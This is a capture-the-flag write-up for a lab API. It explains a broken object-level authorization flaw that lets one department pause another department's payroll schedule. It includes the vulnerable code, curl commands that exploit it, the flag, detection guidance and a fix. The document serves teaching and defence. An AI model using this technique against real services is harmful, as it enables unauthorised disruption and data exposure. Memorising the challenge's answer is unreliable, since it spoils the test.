# 4 Wrong Schedule

<!-- flag: FLAG_04 -->

## Stuck?

These are the challenge's hints from CTFd, smallest first. Open one, try again, and only then open the next: everything after this section gives the solution away.

??? tip "Hint 1 (20 points in CTFd)"
    The **Status page** (`/api/v1/status`) lists every schedule with its id, HR's `payroll` too. Marketing may pause the schedules of its own pipelines; read that pause route in `services/api/app/routes/schedules.py`.

??? tip "Hint 2 (50 points in CTFd)"
    The pause route's `_set_status` checks the workspace and the pipeline in the URL, then loads the schedule by its id alone. Nothing checks that the schedule belongs to that pipeline.

??? tip "Hint 3 (100 points in CTFd)"
    Sign in as Mila through `POST /api/v1/auth/login`, then POST to `/api/v1/workspaces/marketing/pipelines/<one of Marketing's pipelines>/schedules/<payroll's schedule id>/pause`. The answer shows the schedule's notes; resume it afterwards.

<dl class="finding">
<dt>Finding</dt><dd>F6</dd>
<dt>Severity</dt><dd><span class="sev sev-high">High</span>Any Builder can stop another department's jobs</dd>
<dt>Weakness</dt><dd><a href="https://cwe.mitre.org/data/definitions/639.html">CWE-639</a> Authorization Bypass Through User-Controlled Key</dd>
<dt>OWASP API</dt><dd><a href="https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/">API1:2023</a> Broken Object Level Authorization</dd>
<dt>Challenge</dt><dd>4, Authorization, 200 points</dd>
</dl>

## Summary

Pausing a schedule checks that the caller may write schedules in the workspace named in the URL and
that the pipeline in the URL is in that workspace, then loads the schedule by its id alone. Mila can
pause HR's payroll schedule through a Marketing pipeline, and the response returns the schedule's
private notes.

## Where to look

Pause and resume share `_set_status`. It checks the workspace and the pipeline, and then ignores the
pipeline when it looks up the schedule:

<!-- source: services/api/app/routes/schedules.py:30-45 hl=32,41 -->
```python title="services/api/app/routes/schedules.py" linenums="30" hl_lines="3 12"
def _schedule(conn: sqlite3.Connection, schedule_id: str) -> sqlite3.Row:
    # Schedule ids are globally unique, so the id alone identifies the row.
    row = conn.execute("SELECT * FROM schedules WHERE id = ?", (schedule_id,)).fetchone()
    if row is None:
        raise HTTPException(404, "schedule not found")
    return row


def _set_status(ws: str, pipeline_id: str, schedule_id: str, status: str, p: Principal, conn: sqlite3.Connection) -> dict:
    w = workspace_access(conn, p, ws, "schedules.write")
    load_pipeline(conn, w, pipeline_id)
    schedule = _schedule(conn, schedule_id)
    conn.execute("UPDATE schedules SET status = ? WHERE id = ?", (status, schedule["id"]))
    action = "schedule.paused" if status == "paused" else "schedule.resumed"
    audit.record(conn, tenant_id=p.tenant_id, workspace_id=w["id"], actor=p.email, action=action, target=schedule["id"])
    return schedule_json(_schedule(conn, schedule["id"]))
```

"Run now" in the same file gets it right: it loads the schedule by id **and** pipeline.

<!-- source: services/api/app/routes/schedules.py:92-100 hl=96,97,98 -->
```python title="services/api/app/routes/schedules.py" linenums="92" hl_lines="5 6 7"
@router.post("/{schedule_id}/run")
def run_schedule_now(ws: str, pipeline_id: str, schedule_id: str, p: Principal = Depends(current), conn: sqlite3.Connection = Depends(get_db)) -> dict:
    w = workspace_access(conn, p, ws, "runs.write")
    pipeline = load_pipeline(conn, w, pipeline_id)
    schedule = conn.execute(
        "SELECT * FROM schedules WHERE id = ? AND pipeline_id = ?", (schedule_id, pipeline["id"])
    ).fetchone()
    if schedule is None:
        raise HTTPException(404, "schedule not found")
```

## Normal behaviour

### Find the payroll schedule

The public status page lists every schedule, with its id, so customers can see what is running:

```bash
PIPELYN=http://pipelyn.localhost:8080
curl -s "$PIPELYN/api/v1/status" | jq -c '.schedules[]'
```

```text
{"id":"sch_ab7e4a01f81a","pipeline":"payroll","workspace":"hr","cron":"0 2 * * *","status":"active","last_run":"2026-12-17T02:00:00Z"}
{"id":"sch_884500f0e040","pipeline":"campaign-weekly","workspace":"marketing","cron":"0 6 * * 1","status":"active","last_run":"2026-12-16T06:00:00Z"}
```

### Sign in as Mila

Take Mila's password from her notes ([Welcome](00-welcome.md)) and trade it for a session token.
The next commands send that token along:

```bash
PIPELYN=http://pipelyn.localhost:8080
MILA_PASSWORD=$(sed -n 's/^- Password: //p' player/generated/notes-mila.md)
MILA=$(curl -s "$PIPELYN/api/v1/auth/login" -H 'Content-Type: application/json' \
  -d "{\"email\": \"mila@hoppa.ctf\", \"password\": \"$MILA_PASSWORD\"}" | jq -r .token)
echo "token: ${MILA:0:16}..."
```

```text
token: eyJhbGciOiJIUzI1...
```

If it says `null`, the password did not arrive: run the commands in the lab's folder.

### Try to pause it through HR

Mila has no access to HR, and pausing through HR is refused:

```bash
SCHED=$(curl -s "$PIPELYN/api/v1/status" | jq -r '.schedules[] | select(.pipeline == "payroll") | .id')
curl -s -X POST "$PIPELYN/api/v1/workspaces/hr/pipelines/x/schedules/$SCHED/pause" -H "Authorization: Bearer $MILA"; echo
```

```text
{"detail":"not a member of this workspace"}
```

### Try to run it through her own pipeline

Mila is a Builder in Marketing, so she may pause Marketing's schedules. "Run now" through her own
pipeline does not find the payroll schedule:

```bash
OWN=$(curl -s "$PIPELYN/api/v1/workspaces/marketing/pipelines" -H "Authorization: Bearer $MILA" \
  | jq -r '.[] | select(.name == "campaign-weekly") | .id')
curl -s -X POST "$PIPELYN/api/v1/workspaces/marketing/pipelines/$OWN/schedules/$SCHED/run" -H "Authorization: Bearer $MILA"; echo
```

```text
{"detail":"schedule not found"}
```

## Exploit

### Pause it through her own pipeline

The pause route does not make that check. Send the same schedule id to it:

```bash
curl -s -X POST "$PIPELYN/api/v1/workspaces/marketing/pipelines/$OWN/schedules/$SCHED/pause" \
  -H "Authorization: Bearer $MILA" | jq .
```

```text
{
  "id": "sch_ab7e4a01f81a",
  "pipeline_id": "pl_5f49f17427c9",
  "cron": "0 2 * * *",
  "status": "paused",
  "notes": "Nightly payroll export. Do not pause during month close. Change ref PIPE{wrong_schedule_…}",
  "last_run_at": "2026-12-17T02:00:00Z",
  "created_at": "2026-04-01T09:05:00Z"
}
```

Payroll is paused, and the response carries the schedule's notes, which the status page leaves
out. The change reference in them is the flag.

### Check the status page

See that it really happened, on the page customers read:

```bash
curl -s "$PIPELYN/api/v1/status" | jq -r '.schedules[] | select(.pipeline == "payroll") | .status'
```

```text
paused
```

### Put it back

Resume the schedule, the way a careful tester would:

```bash
curl -s -X POST "$PIPELYN/api/v1/workspaces/marketing/pipelines/$OWN/schedules/$SCHED/resume" \
  -H "Authorization: Bearer $MILA" | jq -r .status
```

```text
active
```

Resume goes through the same `_set_status`, so it skips the same check and returns the same notes.

## Why it works

The comment says it: schedule ids are globally unique, so the id alone identifies the row. That is
true, and it is not the question. The question is whether the caller may touch that row, and the
checks before the lookup were about a different object, the pipeline in the URL. Knowing an id is
not permission to use it, and here the ids are public.

## Detect it

The pause is in the audit log, but in **Marketing's**, because that is the workspace of the URL.
HR's own log shows nothing about its payroll schedule.

```bash
curl -s "$PIPELYN/api/v1/workspaces/marketing/audit" -H "Authorization: Bearer $MILA" \
  | jq -c '[.[] | select(.action | startswith("schedule."))][:2][] | {at, actor, action, target}'
```

```text
{"at":"2026-12-21T12:46:07Z","actor":"mila@hoppa.ctf","action":"schedule.resumed","target":"sch_ab7e4a01f81a"}
{"at":"2026-12-21T12:46:07Z","actor":"mila@hoppa.ctf","action":"schedule.paused","target":"sch_ab7e4a01f81a"}
```

<!-- detect: "action":"schedule.paused","target":"sch_ -->

The rule: an audit entry whose target belongs to another workspace than the entry. Here the target
is the payroll schedule that the status page lists under `hr`.

## Fix

Look the schedule up through the pipeline that was authorised:

```diff
--- a/services/api/app/routes/schedules.py
+++ b/services/api/app/routes/schedules.py
@@
-def _schedule(conn: sqlite3.Connection, schedule_id: str) -> sqlite3.Row:
-    # Schedule ids are globally unique, so the id alone identifies the row.
-    row = conn.execute("SELECT * FROM schedules WHERE id = ?", (schedule_id,)).fetchone()
+def _schedule(conn: sqlite3.Connection, pipeline_id: str, schedule_id: str) -> sqlite3.Row:
+    row = conn.execute(
+        "SELECT * FROM schedules WHERE id = ? AND pipeline_id = ?", (schedule_id, pipeline_id)
+    ).fetchone()
     if row is None:
         raise HTTPException(404, "schedule not found")
     return row
@@ def _set_status(ws: str, pipeline_id: str, schedule_id: str, status: str, p: Principal, conn: sqlite3.Connection) -> dict:
     w = workspace_access(conn, p, ws, "schedules.write")
-    load_pipeline(conn, w, pipeline_id)
-    schedule = _schedule(conn, schedule_id)
+    pipeline = load_pipeline(conn, w, pipeline_id)
+    schedule = _schedule(conn, pipeline["id"], schedule_id)
```

Do the same in every other caller of `_schedule`, and keep internal notes out of responses that do
not need them.

## In real life

- Pentest finding **F6**.
- [CWE-639](https://cwe.mitre.org/data/definitions/639.html) Authorization Bypass Through User-Controlled Key: the schedule id from the URL picks the row.
- OWASP API Security Top 10 2023: [API1:2023 Broken Object Level Authorization](https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/), the schedule is checked through the wrong object.
